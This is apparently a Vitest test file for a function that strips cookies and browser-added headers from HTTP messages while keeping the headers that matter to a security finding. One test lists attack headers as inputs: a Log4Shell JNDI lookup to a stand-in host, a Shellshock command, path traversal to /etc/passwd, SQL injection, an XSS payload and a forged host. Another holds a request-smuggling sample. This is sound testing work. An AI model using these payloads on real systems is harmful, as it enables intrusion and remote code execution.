import { describe, expect, it } from "vitest";
import { stripHttp } from "../src/http-message";

const REQUEST = `POST /api/v3/refunds?dry=0 HTTP/2
Host: pay.nordlys.example
Cookie: session=8f1c2; _ga=GA1.2.3
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="150", "Not?A_Brand";v="24"
Sec-Fetch-Mode: cors
Accept: */*
Accept-Encoding: gzip, deflate, br
Origin: https://portal.nordlys.example
Referer: https://portal.nordlys.example/invoices
Authorization: Bearer abc
Content-Type: application/json
Content-Length: 34
X-Merchant: m_other

{"cookie": "stays",
User-Agent: in the body
`;

describe("a message without what nobody needs", () => {
  it("leaves out cookies and what a browser adds, and nothing else", () => {
    const { text, removed } = stripHttp(REQUEST);
    expect(text).toBe(`POST /api/v3/refunds?dry=0 HTTP/2
Host: pay.nordlys.example
Origin: https://portal.nordlys.example
Authorization: Bearer abc
Content-Type: application/json
X-Merchant: m_other

{"cookie": "stays",
User-Agent: in the body
`);
    expect(removed).toEqual(["Cookie", "User-Agent", "Sec-Ch-Ua", "Sec-Fetch-Mode", "Accept", "Accept-Encoding", "Referer", "Content-Length"]);
    // A second time there is nothing left to do.
    expect(stripHttp(text)).toEqual({ text, removed: [] });
  });

  it("keeps the flags of a cookie that is set, and what can be the finding", () => {
    const { text, removed } = stripHttp("HTTP/1.1 200 OK\r\nDate: Sat, 26 Dec 2026 10:00:00 GMT\r\nServer: nginx/1.18.0\r\nX-Cache: HIT\r\nCache-Control: public\r\nSet-Cookie: session=8f1c2; Path=/; HttpOnly\r\nSet-Cookie: old=; Max-Age=0\r\nCF-Ray: 1\r\n\r\nhello");
    expect(text).toBe("HTTP/1.1 200 OK\nServer: nginx/1.18.0\nX-Cache: HIT\nCache-Control: public\nSet-Cookie: session=…; Path=/; HttpOnly\nSet-Cookie: old=; Max-Age=0\n\nhello");
    expect(removed).toEqual(["Date", "the value of Set-Cookie", "CF-Ray"]);
    expect(stripHttp(text).removed).toEqual([]);
  });

  it("keeps a header that carries the attack", () => {
    for (const line of ["User-Agent: ${jndi:ldap://x.example/a}", "User-Agent: () { :; }; /bin/id", "Cookie: lang=../../etc/passwd", "Cookie: id=1' OR '1'='1", "Referer: https://x.example/<svg onload=alert(1)>", "X-Forwarded-Host: evil.example"]) {
      expect(stripHttp(`GET / HTTP/1.1\nHost: a\n${line}\nAccept: */*`).text, line).toBe(`GET / HTTP/1.1\nHost: a\n${line}`);
    }
  });

  it("leaves the length alone when the message is cut in two ways", () => {
    const smuggled = "POST / HTTP/1.1\nHost: a\nContent-Length: 6\nTransfer-Encoding: chunked\nConnection: keep-alive\n\n0\n\nG";
    expect(stripHttp(smuggled)).toEqual({ text: smuggled, removed: [] });
  });

  it("takes a value that goes on in the next line with it, and leaves what isn't a header", () => {
    expect(stripHttp("GET / HTTP/1.1\nCookie: a=1;\n  b=2\nHost: a\n  still host\n[…]").text).toBe("GET / HTTP/1.1\nHost: a\n  still host\n[…]");
    for (const text of ["", "GET / HTTP/1.1", "no message at all\nbut two lines"]) expect(stripHttp(text)).toEqual({ text, removed: [] });
  });
});
